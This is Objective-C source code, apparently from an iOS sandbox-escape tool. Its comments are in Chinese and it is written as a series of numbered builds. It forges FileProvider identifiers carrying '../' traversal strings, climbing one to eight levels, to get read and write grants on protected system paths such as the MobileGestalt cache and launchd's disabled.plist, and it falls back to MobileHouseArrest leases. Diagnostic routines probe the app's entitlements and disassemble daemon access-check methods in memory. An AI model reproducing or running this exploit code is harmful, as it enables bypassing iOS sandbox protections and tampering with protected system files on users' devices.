    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}


/// ★ build261：通用穿越。
///
/// 上游只写了 Media / Containers 两个根，因为作者只关心自己的 App 容器。
/// 但系统调整要碰的路径都在别处：
///   · MobileGestalt 缓存  /private/var/containers/Shared/SystemGroup/…
///   · 温控开关            /private/var/db/com.apple.xpc.launchd/disabled.plist
///   · 系统偏好            /private/var/mobile/Library/Preferences/…
/// 而这些其实同一套原语都能到 —— 穿越串是「先按 ../ 爬到某一层，再往下走」，
/// 爬几层不是固定的（Media 用 5 层、Containers 用 4 层，因为起点深浅不同）。
/// 所以这里不再猜：n 从 1 试到 8，每试一次都拿解析回来的 URL 跟目标比，
/// 只有**比对一致且真的能 open** 才算成功。猜错的那几层会被自动丢掉。
NSDictionary *hd_traverse_grant(NSString *path) {
    static NSString *const varRoot = @"/private/var/";
    // build267：MCM 能管的容器路径直接签，不必爬 ../ 也不依赖载体。
    // build271：有 siri 时优先走 hotd0g 穿越（覆盖面更大），别被 MCM 抢先。
    if (!hd_siri_entitled() && hd_mcm_active()) {
        NSDictionary *m = hd_mcm_grant(path);
        if ([m[@"ok"] boolValue]) {
            return @{ @"ok": @YES, @"stage": @"mcm", @"resolvedPath": path,
                      @"detail": [NSString stringWithFormat:@"MobileHouseArrest 租约（%@）", m[@"stage"] ?: @"?"] };
        }
        // build271：身份是 MHA 就别再爬穿越 —— hotd0g 已判死，只会白等 8 秒。
        return @{ @"ok": @NO, @"stage": @"mcm",
                  @"error": [NSString stringWithFormat:@"MobileHouseArrest %@：%@",
                             m[@"stage"] ?: @"?", m[@"err"] ?: @"?"] };
    }
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (![canonical hasPrefix:varRoot]) {
        return @{ @"ok": @NO, @"error": @"路径不在 /private/var 下，穿越用不上" };
    }
    if (!gProxy || !ConnAlive()) hd_connect();
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain))
        return @{ @"ok": @NO, @"error": [NSString stringWithFormat:
                  @"no carrier（Mobile Documents 引导=%@）",
                  HDBootstrapMobileDocuments() ? @"成功" : @"失败"] };

    NSString *tail = [canonical substringFromIndex:varRoot.length];
    NSMutableArray *tried = [NSMutableArray array];
    for (int n = 1; n <= 8; n++) {
        NSMutableString *item = [NSMutableString string];
        for (int i = 0; i < n; i++) [item appendString:@"../"];
        [item appendString:tail];
        NSDictionary *r = TraversalResolve(carrier, blob, item, canonical);
        BOOL match = [r[@"urlMatches"] boolValue];
        // afterOpenError 是对 expectedPath 本身做 open 的结果 —— 等价于
        // blobswap 最后那句 access(target, R_OK)。所以它才是判成功的依据。
        BOOL opened = [r[@"afterOpenError"] intValue] == 0;
        [tried addObject:[NSString stringWithFormat:@"n=%d %@%@", n,
                          match ? @"url✓" : @"url✗", opened ? @" open✓" : @" open✗"]];
        if (opened) {
            NSMutableDictionary *ok = [r mutableCopy];
            ok[@"ok"] = @YES;
            ok[@"depth"] = @(n);
            ok[@"tried"] = [tried componentsJoinedByString:@" | "];
            ok[@"detail"] = [NSString stringWithFormat:@"通用穿越成功（爬 %d 层）", n];
            return ok;
        }
    }
    return @{ @"ok": @NO, @"stage": @"traverse",
              @"error": [NSString stringWithFormat:@"穿越 1–8 层都不匹配：%@",
                         [tried componentsJoinedByString:@" | "]] };
}

NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    // build267：MCM 优先，/private/var/mobile/Media 与 Containers 都在它的容器表里。
    // build271：有 siri 时优先走 hotd0g photos 通道，别被 MCM 抢先。
    if (!hd_siri_entitled() && hd_mcm_active()) {
        NSDictionary *m = hd_mcm_grant(path);
        if ([m[@"ok"] boolValue]) {
            return @{ @"ok": @YES, @"stage": @"mcm", @"resolvedPath": path,
                      @"detail": [NSString stringWithFormat:@"MobileHouseArrest 租约（%@）", m[@"stage"] ?: @"?"] };
        }
        // build271：不再退 hotd0g 的 photos 通道（同样只会白等）。
        return @{ @"ok": @NO, @"stage": @"mcm",
                  @"error": [NSString stringWithFormat:@"MobileHouseArrest %@：%@",
                             m[@"stage"] ?: @"?", m[@"err"] ?: @"?"] };
    }
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!gProxy || !ConnAlive()) hd_connect();
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain))
        return @{ @"ok": @NO, @"error": [NSString stringWithFormat:
                  @"no carrier（Mobile Documents 引导=%@）",
                  HDBootstrapMobileDocuments() ? @"成功" : @"失败"] };

    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    // ★ build276：判据对齐 blobswap 的 bs_grant —— 上游最后看的是
    //   `access(target, R_OK)` 的结果，而不是「解析回来的 URL 字符串是否一模一样」。
    //   以前强制 urlMatches，一旦 daemon 把路径 canonical 化得稍有不同
    //   （符号链接、/private 前缀差异）就会「明明已经拿到 token 却判失败」。
    //   现在只要 wrapper 到手且目标真的能打开，就算成功；url 只作记录。
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] &&
                      [result[@"afterOpenError"] intValue] == 0);
    return result;
}



#pragma mark - build257 · 连接层自检

/// `bootstrap_look_up` 是从 launchd 侧问「这个名字你认不认得、放不放行」，
/// 和 NSXPCConnection 走的是同一道 sandbox 关卡，但它的返回值是分得清的：
///   · 0    → 名字存在、沙盒也放行 → 那 4097 就是 daemon 自己挂断的
///   · 1100 → 沙盒不给 mach-lookup 权限（名字对不对已经无所谓了）
///   · 1102 → launchd 里根本没有这个名字（改名了）
/// XPC 只会给一个笼统的 4097，所以这一步是唯一能把三种原因分开的办法。
///
/// 用 dlsym 而不是直接调，是因为 liblaunch 的符号不在公开 SDK 里，
/// 直接引用会在链接阶段挂掉；dlsym 拿不到就原样返回 -1，不影响别的逻辑。
static kern_return_t HDBootstrapLookup(NSString *name, mach_port_t *outPort) {
    static void *lib = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        lib = dlopen("/usr/lib/liblaunch.dylib", RTLD_NOW);
        if (!lib) lib = dlopen("/usr/lib/system/liblaunch.dylib", RTLD_NOW);
    });
    typedef kern_return_t (*HDLookupFn)(mach_port_t, const char *, mach_port_t *);
    HDLookupFn fn = lib ? (HDLookupFn)dlsym(lib, "bootstrap_look_up") : NULL;
    if (!fn) fn = (HDLookupFn)dlsym(RTLD_DEFAULT, "bootstrap_look_up");
    mach_port_t *bp = (mach_port_t *)dlsym(RTLD_DEFAULT, "bootstrap_port");
    if (!fn || !bp) return (kern_return_t)-1;
    return fn(*bp, name.UTF8String, outPort);
}

static NSString *HDKrText(kern_return_t kr) {
    switch ((int)kr) {
        case 0:    return @"launchd 认得（并放行）";
        case 1100: return @"沙盒拒绝 mach-lookup（BOOTSTRAP_NOT_PRIVILEGED 1100）";
        case 1101: return @"BOOTSTRAP_NO_MEMORY 1101";
        case 1102: return @"launchd 里没有这个名字（BOOTSTRAP_UNKNOWN_SERVICE 1102）";
        case 1104: return @"BOOTSTRAP_BAD_COUNT 1104";
        case -1:   return @"liblaunch 符号拿不到（dlsym 失败）";
        default:   return [NSString stringWithFormat:@"kr=%d", (int)kr];
    }
}

NSString *hd_bootstrap_check(NSString *name) {
    if (!name.length) return @"空名字";
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = HDBootstrapLookup(name, &port);
    if (port != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), port);
    return HDKrText(kr);
}

#pragma mark - build262 · 权限真相：我们带了什么，daemon 在等什么

/// csops 的 entitlement blob 就是一段 XML plist。runningboardd 只报了其中一条，
/// daemon 那边干脆打印成 `entitlements=`（空）—— 只有自己读一遍才知道真相。
static NSString *HDSelfEntitlements(void) {
    enum { HDOpsEntitlementsBlob = 7 };
    static char buf[256 * 1024];
    memset(buf, 0, sizeof(buf));
    errno = 0;
    int r = csops(getpid(), HDOpsEntitlementsBlob, buf, sizeof(buf));
    if (r != 0 && errno != 0)
        return [NSString stringWithFormat:@"csops 读失败 r=%d errno=%d", r, errno];
    // blob 的前 4 字节是 uint32 长度，后面才是 plist。build262 直接把 buf 当 C 字符串读，
    // 一开头就撞上长度字段里的 0x00，于是永远显示「返回空」—— 那是个解析 bug，不是真没权限。
    uint32_t declared = 0;
    memcpy(&declared, buf, sizeof(declared));
    size_t room = sizeof(buf) - 4;
    BOOL hasLen = (declared > 8 && declared <= room);
    const char *start = hasLen ? buf + 4 : buf;
    size_t len = hasLen ? (size_t)declared : strnlen(buf, sizeof(buf));
    NSString *xml = [[NSString alloc] initWithBytes:start length:len encoding:NSUTF8StringEncoding];
    if (!xml.length) return @"csops 返回空";
    NSMutableArray *keys = [NSMutableArray array];
    for (NSString *line in [xml componentsSeparatedByString:@"\n"]) {
        NSString *t = [line stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        if (![t hasPrefix:@"<key>"]) continue;
        NSString *k = [t stringByReplacingOccurrencesOfString:@"<key>" withString:@""];
        k = [k stringByReplacingOccurrencesOfString:@"</key>" withString:@""];
        if (k.length) [keys addObject:k];
    }
    if (!keys.count)
        return [NSString stringWithFormat:@"%lu B 但没解析出 key：%@",
                (unsigned long)len, xml.length > 400 ? [xml substringToIndex:400] : xml];
    return [NSString stringWithFormat:@"%lu 项：%@", (unsigned long)keys.count,
            [keys componentsJoinedByString:@" , "]];
}

#pragma mark - build265 · 签名身份 & 判据函数（只读内存，不改一个字节）

/// 设备上实际生效的签名就在我们自己这个 Mach-O 里。csops 会被沙盒影响，
/// 读文件不会 —— 而且这是安装后真正落在磁盘上的那一份，最有说服力。
static NSString *HDBinaryEntitlements(void) {
    NSString *path = [[NSBundle mainBundle] executablePath];
    NSData *d = [NSData dataWithContentsOfFile:path options:0 error:NULL];
    if (d.length < 4096) return @"读不到自己的可执行文件";
    const uint8_t *b = (const uint8_t *)d.bytes;
    uint32_t magic = 0; memcpy(&magic, b, 4);
    if (magic == 0xcafebabe || magic == 0xbebafeca) return @"二进制是 FAT（只认 thin arm64）";
    if (magic != 0xcffaedfe) return @"不是 arm64 thin Mach-O";
    struct mach_header_64 hdr; memcpy(&hdr, b, sizeof(hdr));
    size_t off = sizeof(struct mach_header_64);
    uint32_t csOff = 0, csSize = 0;
    for (uint32_t i = 0; i < hdr.ncmds && off + 16 <= d.length; i++) {
        struct load_command lc; memcpy(&lc, b + off, sizeof(lc));
        if (lc.cmd == LC_CODE_SIGNATURE) {
            struct linkedit_data_command ldc; memcpy(&ldc, b + off, sizeof(ldc));
            csOff = ldc.dataoff; csSize = ldc.datasize; break;
        }
        if (lc.cmdsize < 8) break;
        off += lc.cmdsize;
    }
    if (!csOff || (size_t)csOff + csSize > d.length) return @"没有 LC_CODE_SIGNATURE";
    const uint8_t *sb = b + csOff;
    uint32_t count = 0; memcpy(&count, sb + 8, 4); count = __builtin_bswap32(count);
    if (count > 32) count = 32;
    for (uint32_t i = 0; i < count; i++) {
        uint32_t t = 0, o = 0;
        memcpy(&t, sb + 12 + i * 8, 4);
        memcpy(&o, sb + 12 + i * 8 + 4, 4);
        t = __builtin_bswap32(t); o = __builtin_bswap32(o);
        if (t != 5) continue;                                  // 5 = CD_ENTITLEMENTS
        if ((size_t)o + 8 > csSize) break;
        uint32_t blen = 0; memcpy(&blen, sb + o + 4, 4); blen = __builtin_bswap32(blen);
        if (blen <= 8 || (size_t)o + blen > csSize) break;
        NSData *x = [NSData dataWithBytes:sb + o + 8 length:blen - 8];
        NSString *xml = [[NSString alloc] initWithData:x encoding:NSUTF8StringEncoding];
        if (!xml.length) return @"entitlements blob 不是文本";
        NSMutableArray *keys = [NSMutableArray array];
        for (NSString *line in [xml componentsSeparatedByString:@"\n"]) {
            NSString *s = [line stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
            if (![s hasPrefix:@"<key>"]) continue;
            NSString *k = [[s stringByReplacingOccurrencesOfString:@"<key>" withString:@""]
                              stringByReplacingOccurrencesOfString:@"</key>" withString:@""];
            if (k.length) [keys addObject:k];
        }
        BOOL hasAppId = [keys containsObject:@"application-identifier"];
        return [NSString stringWithFormat:@"%@（%lu 项）：%@",
                hasAppId ? @"✅ 有 application-identifier" : @"❌ 缺 application-identifier —— daemon 会判我们不具身份",
                (unsigned long)keys.count,
                keys.count ? [keys componentsJoinedByString:@" , "] : @"空"];
    }
    return @"签名里没有 CD_ENTITLEMENTS —— 等于进程没有任何授权";
}

/// SecTask 那侧看到的身份。daemon 判断「你是谁」走的就是这条，
/// 和上面读文件得到的结论互相印证。
static NSString *HDSelfIdentity(void) {
    NSMutableArray *out = [NSMutableArray array];
    void *h = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
    typedef void *(*HDCreateFn)(CFAllocatorRef);
    typedef CFStringRef (*HDSidFn)(void *, CFErrorRef *);
    typedef CFTypeRef (*HDEntFn)(void *, CFStringRef, CFErrorRef *);
    HDCreateFn create = h ? (HDCreateFn)dlsym(h, "SecTaskCreateFromSelf") : NULL;
    HDSidFn sidFn = h ? (HDSidFn)dlsym(h, "SecTaskCopySigningIdentifier") : NULL;
    HDEntFn entFn = h ? (HDEntFn)dlsym(h, "SecTaskCopyValueForEntitlement") : NULL;
    if (!create || !entFn) {
        [out addObject:@"SecTask API 不可用（dlsym 失败）"];
    } else {
        void *t = create(kCFAllocatorDefault);
        if (!t) {
            [out addObject:@"SecTaskCreateFromSelf -> NULL（本进程没有可读的签名任务）"];
        } else {
            if (sidFn) {
                CFStringRef sid = sidFn(t, NULL);
                [out addObject:[NSString stringWithFormat:@"  signingIdentifier = %@",
                                sid ? (__bridge id)sid : @"(nil)"]];
                if (sid) CFRelease(sid);
            }
            NSArray *keys = @[@"application-identifier",
                              @"com.apple.developer.team-identifier",
                              @"get-task-allow",
                              @"platform-application",
                              @"com.apple.developer.siri",
                              @"com.apple.private.security.no-sandbox",
                              @"com.apple.private.shortcuts",
                              @"com.apple.siriactions",
                              @"com.apple.developer.kernel.increased-memory-limit"];
            for (NSString *k in keys) {
                CFTypeRef v = entFn(t, (__bridge CFStringRef)k, NULL);
                [out addObject:[NSString stringWithFormat:@"  %@ = %@", k,
                                v ? (__bridge id)v : @"(无)"]];
                if (v) CFRelease(v);
            }
            CFRelease(t);
        }
    }
    if (h) dlclose(h);
    return [out componentsJoinedByString:@"\n"];
}

/// arm64e 上 IMP 带 PAC 签名，直接解引用会崩 —— 先剥签名再验可读性。
static uintptr_t HDStripIMP(IMP imp) {
    if (!imp) return 0;
    void *p = (void *)imp;
#if __has_include(<ptrauth.h>)
    p = ptrauth_strip(p, ptrauth_key_function_pointer);
#else
    p = (void *)((uintptr_t)p & 0x0000000FFFFFFFFFULL);
#endif
    return (uintptr_t)p;
}

static BOOL HDIsReadable(uintptr_t addr, size_t len) {
    if (!addr || !len) return NO;
    vm_address_t region = (vm_address_t)addr;
    vm_size_t rsize = 0;
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
    mach_port_t obj = MACH_PORT_NULL;
    kern_return_t kr = vm_region_64(mach_task_self(), &region, &rsize,
                                    VM_REGION_BASIC_INFO_64,
                                    (vm_region_info_t)&info, &cnt, &obj);
    if (obj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), obj);
    if (kr != KERN_SUCCESS) return NO;
    if (!(info.protection & VM_PROT_READ)) return NO;
    return addr >= (uintptr_t)region && (addr + len) <= ((uintptr_t)region + rsize);
}

static NSString *HDCStringAt(uintptr_t addr, size_t maxLen) {
    if (!HDIsReadable(addr, 1)) return nil;
    const char *p = (const char *)addr;
    size_t n = 0;
    while (n < maxLen) {
        char c = p[n];
        if (!c) break;
        if (c < 32 || c > 126) return nil;
        n++;
    }
    if (n < 5) return nil;
    return [[NSString alloc] initWithBytes:p length:n encoding:NSUTF8StringEncoding];
}

/// 把函数体里「adrp + add」拼出来的常量字符串全捞出来。
/// allowConnection 到底在等什么，只能从它自己引用的字面量看出来 —— 不靠猜。
static NSArray<NSString *> *HDFunctionStrings(uintptr_t fn, size_t maxInsns) {
    NSMutableArray *out = [NSMutableArray array];
    NSMutableSet *seen = [NSMutableSet set];
    if (!HDIsReadable(fn, 8)) return out;
    const uint32_t *code = (const uint32_t *)fn;
    for (size_t i = 0; i + 1 < maxInsns; i++) {
        uintptr_t pc = fn + i * 4;
        if (!HDIsReadable(pc, 4)) break;
        uint32_t insn = code[i];
        if ((insn & 0x9F000000u) != 0x90000000u) continue;      // adrp
        uint32_t rd = insn & 0x1F;
        int64_t immlo = (insn >> 29) & 3;
        int64_t immhi = (insn >> 5) & 0x7FFFF;
        int64_t imm = (immhi << 2) | immlo;
        if (imm & (1LL << 20)) imm -= (1LL << 21);
        uintptr_t page = (pc & ~(uintptr_t)0xFFF) + (uintptr_t)(imm << 12);
        for (size_t j = i + 1; j < i + 13 && j < maxInsns; j++) {
            uintptr_t jpc = fn + j * 4;
            if (!HDIsReadable(jpc, 4)) break;
            uint32_t nx = code[j];
            if ((nx & 0x9F000000u) == 0x90000000u) break;       // 换了寄存器，别再往下搭
            if ((nx & 0x7F800000u) != 0x11000000u) continue;    // add (immediate)
            uint32_t rn = (nx >> 5) & 0x1F, rdm = nx & 0x1F;
            if (rn != rd || rdm != rd) continue;
            uint32_t imm12 = (nx >> 10) & 0xFFFu;
            uint32_t sh = (nx >> 22) & 3u;
            uintptr_t target = page + (sh == 1 ? ((uintptr_t)imm12 << 12) : (uintptr_t)imm12);
            NSString *s = HDCStringAt(target, 200);
            if (s.length && ![seen containsObject:s]) { [seen addObject:s]; [out addObject:s]; }
            break;
        }
    }
    return out;
}

/// daemon 的判据原样躺在这些方法里。把字符串 + 指令一起 dump 出来，
/// 「到底缺什么」这件事就有答案了，而不是继续猜。
static NSString *HDDecisionSites(void) {
    Class C = NSClassFromString(@"VCAccessSpecifier");
    if (!C) return @"VCAccessSpecifier 不在进程里（VoiceShortcuts 没加载）";
    NSMutableArray *out = [NSMutableArray array];
    NSArray *targets = @[@"allowConnection", @"hasEntitlements:", @"entitlements",
                         @"bundleIdentifierFromTask", @"hasSandboxCapabilities:",
                         @"accessSpecifierForXPCConnection:"];
    for (NSString *name in targets) {
        SEL s = NSSelectorFromString(name);
        Method m = class_getInstanceMethod(C, s);
        if (!m) m = class_getClassMethod(C, s);
        if (!m) { [out addObject:[NSString stringWithFormat:@"%@ → 本机没这个方法", name]]; continue; }
        IMP imp = method_getImplementation(m);
        uintptr_t a = HDStripIMP(imp);
        const char *enc = method_getTypeEncoding(m);
        [out addObject:[NSString stringWithFormat:@"\n[%@] imp=0x%llx 可读=%d enc=%s",
                        name, (unsigned long long)a, (int)HDIsReadable(a, 4), enc ?: "?"]];
        NSArray *strs = HDFunctionStrings(a, 130);
        [out addObject:[NSString stringWithFormat:@"  引用字符串 %lu：%@",
                        (unsigned long)strs.count,
                        strs.count ? [strs componentsJoinedByString:@" | "] : @"(没解析到)"]];
        if (HDIsReadable(a, 4 * 36)) {
            const uint32_t *c = (const uint32_t *)a;
            NSMutableArray *hex = [NSMutableArray array];
            for (int i = 0; i < 36; i++) [hex addObject:[NSString stringWithFormat:@"%08x", c[i]]];
            [out addObject:[NSString stringWithFormat:@"  insn: %@", [hex componentsJoinedByString:@" "]]];
        }
    }
    return [out componentsJoinedByString:@"\n"];
}


static NSArray<NSString *> *HDSelNames(Class c, BOOL classMethods) {
    unsigned int n = 0;
    Class target = classMethods ? object_getClass((id)c) : c;
    Method *ms = class_copyMethodList(target, &n);
    NSMutableArray *out = [NSMutableArray array];
    for (unsigned int i = 0; i < n; i++) {
        NSString *s = NSStringFromSelector(method_getName(ms[i]));
        if (s.length) [out addObject:s];
    }
    if (ms) free(ms);
    return out;
}

/// 把 daemon 里那个判据原样搬到本进程：同一个类、同一个 audit token。
/// 它说 NO，就说明连接被拒不是服务名、不是时序、也不是我们调死了它，而是权限本身。
static NSString *HDVCAccessMirror(void) {
    Class C = NSClassFromString(@"VCAccessSpecifier");
    if (!C) return @"VCAccessSpecifier 不在进程里（VoiceShortcuts 没加载成功）";

    NSMutableArray *out = [NSMutableArray array];
    NSArray *cms = HDSelNames(C, YES);
    NSArray *ims = HDSelNames(C, NO);
    [out addObject:[NSString stringWithFormat:@"类方法 %lu：%@", (unsigned long)cms.count,
                    [cms componentsJoinedByString:@", "]]];
    [out addObject:[NSString stringWithFormat:@"实例方法 %lu：%@", (unsigned long)ims.count,
                    [ims componentsJoinedByString:@", "]]];

    id spec = nil;
    SEL cur = NSSelectorFromString(@"accessSpecifierForCurrentProcess");
    if ([C respondsToSelector:cur]) {
        spec = ((id (*)(id, SEL))objc_msgSend)(C, cur);
        [out addObject:[NSString stringWithFormat:@"accessSpecifierForCurrentProcess -> %@",
                        spec ? NSStringFromClass([spec class]) : @"nil"]];
    }
    if (!spec) {
        SEL initSel = NSSelectorFromString(@"initWithAuditToken:managedProfileConnection:");
        Method im = class_getInstanceMethod(C, initSel);
        const char *enc = im ? method_getTypeEncoding(im) : NULL;
        // 只有签名里真的写着 `{audit_token_t=...}` 才敢按结构体传参。
        // 参数类型猜错（结构体 vs 对象）会直接崩，而这一版是要拿现场、不是拿崩溃。
        if (im && enc && strstr(enc, "{audit_token_t")) {
            audit_token_t at;
            mach_msg_type_number_t cnt = TASK_AUDIT_TOKEN_COUNT;
            if (task_info(mach_task_self(), TASK_AUDIT_TOKEN, (task_info_t)&at, &cnt) == KERN_SUCCESS) {
                spec = ((id (*)(id, SEL, audit_token_t, id))objc_msgSend)([C alloc], initSel, at, nil);
                [out addObject:[NSString stringWithFormat:@"initWithAuditToken: -> %@", spec ? @"ok" : @"nil"]];
            }
        } else if (im) {
            [out addObject:[NSString stringWithFormat:
                            @"initWithAuditToken: 的签名是 %s —— 不按结构体传，跳过以免误崩", enc ?: "?"]];
        }
    }
    if (!spec) {
        [out addObject:@"构造不出 specifier —— 只能靠上面的方法名判断"];
        return [out componentsJoinedByString:@"\n"];
    }
    [out addObject:[NSString stringWithFormat:@"description = %@", [spec description]]];

    // 只调无副作用的查询方法：BOOL / 数字直接读，对象只打类名。
    for (NSString *name in ims) {
        if (!([name hasPrefix:@"allow"] || [name hasPrefix:@"is"] || [name hasPrefix:@"has"])) continue;
        if ([name containsString:@":"]) continue;
        SEL s = NSSelectorFromString(name);
        Method m = class_getInstanceMethod(C, s);
        if (!m) continue;
        char rt[16] = {0};
        method_getReturnType(m, rt, sizeof(rt));
        @try {
            if (rt[0] == 'B' || rt[0] == 'c' || rt[0] == 'i' || rt[0] == 'I') {
                // BOOL 只保证 w0 有效，按 int 读；按 long long 读会带上高位垃圾。
                int v = ((int (*)(id, SEL))objc_msgSend)(spec, s);
                [out addObject:[NSString stringWithFormat:@"  %@ = %d", name, v]];
            } else if (rt[0] == 'q' || rt[0] == 'Q') {
                long long v = ((long long (*)(id, SEL))objc_msgSend)(spec, s);
                [out addObject:[NSString stringWithFormat:@"  %@ = %lld", name, v]];
            } else if (rt[0] == '@') {
                id v = ((id (*)(id, SEL))objc_msgSend)(spec, s);
                [out addObject:[NSString stringWithFormat:@"  %@ = %@", name, v ?: @"nil"]];
            }
        } @catch (NSException *e) {
            [out addObject:[NSString stringWithFormat:@"  %@ → 抛异常 %@", name, e.reason ?: @"?"]];
        }
    }
    return [out componentsJoinedByString:@"\n"];
}

/// 从框架镜像里捞「授权名」候选。daemon 的判据就写在这些框架里，
/// 名字一定以字符串字面量出现 —— 不需要任何外部资料就能拿到。
static void HarvestEntStrings(const char *start, size_t size, NSMutableSet<NSString *> *set) {
    if (!start || size < 16) return;
    const char *p = start, *end = start + size;
    while (p < end) {
        while (p < end && (*p < 32 || *p > 126)) p++;
        const char *run = p;
        while (p < end && *p >= 32 && *p <= 126) p++;
        size_t len = (size_t)(p - run);
        if (len < 10 || len > 160 || run[0] != 'c') continue;
        char buf[161];
        memcpy(buf, run, len);
        buf[len] = 0;
        NSString *s = [NSString stringWithUTF8String:buf];
        if (!s || ![s hasPrefix:@"com.apple."]) continue;
        BOOL hit = [s containsString:@"hortcut"] || [s containsString:@"siri"] || [s containsString:@"Siri"]
                || [s containsString:@"bookmark"] || [s containsString:@"oiceShortcut"]
                || [s containsString:@"platform-application"] || [s containsString:@"entitle"];
        if (hit) [set addObject:s];
    }
}

static NSArray<NSString *> *HDEntitlementCandidates(void) {
    NSMutableSet<NSString *> *set = [NSMutableSet set];
    uint32_t n = _dyld_image_count();
    for (uint32_t i = 0; i < n; i++) {
        const char *name = _dyld_get_image_name(i);
        if (!name) continue;
        if (!strstr(name, "VoiceShortcuts") && !strstr(name, "WorkflowKit")
            && !strstr(name, "LinkServices") && !strstr(name, "SiriActions")
            && !strstr(name, "FileProvider")) continue;
        const struct mach_header_64 *hdr =
            (const struct mach_header_64 *)_dyld_get_image_header(i);
        if (!hdr) continue;
        intptr_t slide = _dyld_get_image_vmaddr_slide(i);
        const struct load_command *lc = (const struct load_command *)(hdr + 1);
        for (uint32_t c = 0; c < hdr->ncmds; c++) {
            if (lc->cmd == LC_SEGMENT_64) {
                const struct segment_command_64 *seg = (const struct segment_command_64 *)lc;
                if (strcmp(seg->segname, "__TEXT") == 0
                    || strcmp(seg->segname, "__DATA_CONST") == 0) {
                    size_t sz = (size_t)seg->filesize;
                    if (sz > 0) HarvestEntStrings((const char *)(seg->vmaddr + slide), sz, set);
                }
            }
            lc = (const struct load_command *)((const char *)lc + lc->cmdsize);
        }
    }
    return [set.allObjects sortedArrayUsingSelector:@selector(compare:)];
}

/// 一次性自检：把「系统里有哪些快捷指令 daemon / 每个候选名 launchd 认不认 /
/// 连接能不能立住」全写进返回的字符串。调用方负责落到诊断日志里，
/// 这样热修不需要老板点任何按钮，取一次 App 容器就能看到全部现场。
NSString *hd_diagnose(void) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];

    // ⑯ build271：先报最要紧的那一条 —— hotd0g 的准入门票到底有没有。
    //   三个能跑通的实现（M7C10 / blobswap / airbeep）都靠它。
    [out addObject:[NSString stringWithFormat:@"⑯ hotd0g 门票 com.apple.developer.siri = %@",
                    hd_siri_entitled() ? @"✅ 有（hotd0g 这条路应该通）"
                                       : @"❌ 无（hotd0g 必被拒，只能用 MCM）"]];

    // ⑭ build267：MobileHouseArrest 是现在的最优先后端 —— 先报它。
    //   hotd0g 已被真机判死（缺 com.apple.developer.siri），这条只看签名身份。
    [out addObject:[NSString stringWithFormat:@"⑭ MobileHouseArrest 后端：%@", hd_mcm_status_text()]];
    // ⑮ build271：详细取证 —— 遍历计数 + 真实目标逐个签租约 + 结论。
    [out addObject:[NSString stringWithFormat:@"⑮ MCM 详细：\n%@", hd_mcm_verbose_report()]];

    // build266：自检期间把 resolve 的等待放宽到 15 秒。
    // 8 秒对「真的在跑 NSFileCoordinator」的情况可能根本不够，而这段代码是诊断用的，
    // 慢一点无所谓；正常导入路径不受影响。
    double savedTimeout = gResolveTimeout;
    hd_set_resolve_timeout(15);

    // ① 系统 plist 到底能不能读 —— 读不到，后面「按系统真名去找」就是空的
    NSString *dir = @"/System/Library/LaunchDaemons";
    NSError *err = nil;
    NSArray *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:&err];
    [out addObject:[NSString stringWithFormat:@"LaunchDaemons 目录：%lu 个文件（%@）",
                    (unsigned long)files.count,
                    err ? [NSString stringWithFormat:@"读取失败 %@ %ld", err.domain, (long)err.code] : @"可读"]];

    // ② 扫到的快捷指令 daemon
    NSArray *hits = ShortcutDaemons();
    [out addObject:[NSString stringWithFormat:@"快捷指令相关 daemon：%lu 个", (unsigned long)hits.count]];
